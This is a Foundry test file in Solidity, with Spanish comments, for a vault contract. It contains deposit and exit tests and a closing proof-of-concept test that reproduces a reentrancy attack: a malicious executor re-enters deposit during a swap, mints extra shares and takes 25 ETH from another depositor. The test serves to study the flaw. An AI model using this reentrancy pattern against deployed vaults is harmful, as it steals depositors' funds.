// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

import {Test} from "forge-std/Test.sol";
import {LibertifyVault} from "../src/LibertifyVault.sol";
import {Router, HonestExecutor} from "./mocks/Router.sol";
import {MaliciousExecutor} from "./attackers/MaliciousExecutor.sol";

/// Tests minimalistas y pavos, sin atacante: depositar y salir.
contract LibertifyVaultTest is Test {
    LibertifyVault vault;
    Router router;
    HonestExecutor honest;

    address alice = makeAddr("alice");
    address bob = makeAddr("bob");

    function setUp() public {
        router = new Router();
        vault = new LibertifyVault(router);
        honest = new HonestExecutor();
        vm.deal(alice, 100 ether);
        vm.deal(bob, 100 ether);
    }

    function test_FirstDepositGetsOneSharePerWei() public {
        vm.prank(alice);
        uint256 shares = vault.deposit{value: 100 ether}(address(honest));

        assertEq(shares, 100 ether);
        assertEq(vault.totalSupply(), 100 ether);
        assertEq(address(vault).balance, 100 ether);
    }

    function test_SecondDepositGetsProportionalShares() public {
        vm.prank(alice);
        vault.deposit{value: 100 ether}(address(honest));
        vm.prank(bob);
        uint256 shares = vault.deposit{value: 50 ether}(address(honest));

        // Bob agrega el 50 % de lo que había: recibe el 50 % de las shares que había.
        assertEq(shares, 50 ether);
    }

    function test_ExitReturnsDeposits() public {
        vm.prank(alice);
        vault.deposit{value: 100 ether}(address(honest));
        vm.prank(bob);
        vault.deposit{value: 50 ether}(address(honest));

        vm.prank(bob);
        assertEq(vault.exit(), 50 ether);
        vm.prank(alice);
        assertEq(vault.exit(), 100 ether);

        assertEq(alice.balance, 100 ether);
        assertEq(bob.balance, 100 ether);
        assertEq(address(vault).balance, 0);
    }

    function test_RevertsWithoutValue() public {
        vm.prank(alice);
        vm.expectRevert(LibertifyVault.ZeroDeposit.selector);
        vault.deposit(address(honest));
    }

    // ---------------------------------------------------------------------------------------
    // PoC: el ataque de Libertify, simplificado
    // ---------------------------------------------------------------------------------------

    /// Alice deposita 100. El atacante hace un depósito de 100 que, durante el swap y antes de
    /// devolver su resultado, dispara otro de 100. El de afuera divide la `totalSupply` nueva
    /// (200) por la foto vieja de `nav` (100) y recibe 200 shares en lugar de 100.
    function test_Exploit_ReentrancyMintsExtraShares() public {
        vm.prank(alice);
        vault.deposit{value: 100 ether}(address(honest));

        MaliciousExecutor attacker = new MaliciousExecutor{value: 200 ether}(vault);
        attacker.attack(100 ether, 100 ether);

        // El atacante puso 200 y se llevó 225: los 25 de más son de Alice.
        assertEq(address(attacker).balance, 225 ether, "el atacante gana 25 ETH");

        // A Alice le quedan 100 shares de las 100 que hay, pero el vault tiene solo 75 ETH.
        vm.prank(alice);
        uint256 recovered = vault.exit();
        assertEq(recovered, 75 ether, "Alice pierde 25 ETH");
        assertEq(address(vault).balance, 0);
    }
}
